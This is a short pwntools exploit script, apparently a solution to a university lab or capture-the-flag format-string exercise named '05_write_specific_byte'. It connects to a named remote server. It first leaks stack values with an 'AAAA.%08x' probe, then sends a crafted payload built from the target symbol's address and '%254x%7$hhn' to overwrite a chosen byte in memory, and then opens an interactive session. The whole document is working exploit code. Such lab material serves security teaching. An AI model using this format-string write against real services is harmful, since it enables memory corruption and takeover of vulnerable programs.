from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23195

# Step 1 - Verify that the 7th register has 41414141 (we control the 7th register)
s = remote(SERVER, PORT, timeout=9999)
s.sendline(b"AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x")
response = s.recvline()
print(response)
s.close()

# Step 2 - Write to the 7th register
s = remote(SERVER, PORT, timeout=9999)
elf = ELF("05_write_specific_byte")
target_address = elf.symbols["target"]
s.sendline(p32(target_address + 3) + b"%254x%7$hhn")
s.interactive()
